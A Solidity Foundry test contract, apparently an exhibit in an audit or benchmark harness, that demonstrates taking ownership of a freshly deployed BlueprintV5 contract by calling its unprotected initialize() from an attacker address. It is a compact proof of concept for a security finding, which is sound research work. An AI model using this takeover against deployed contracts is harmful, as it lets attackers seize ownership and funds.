// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import {BlueprintV5} from "../../src/BlueprintV5.sol";

contract Exploit_230_L15_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        address attacker = address(0xA77AC4);
        _attacker(attacker);

        BlueprintV5 fresh = new BlueprintV5();
        _protocol(address(fresh));

        bytes memory data = abi.encodeWithSignature("initialize()");
        vm.prank(attacker);
        bool ok = _bypass("initializeUnprotected", address(fresh), data);

        assertTrue(ok, "initialize did not succeed");
        assertEq(fresh.owner(), attacker, "attacker did not gain ownership");
    }
}
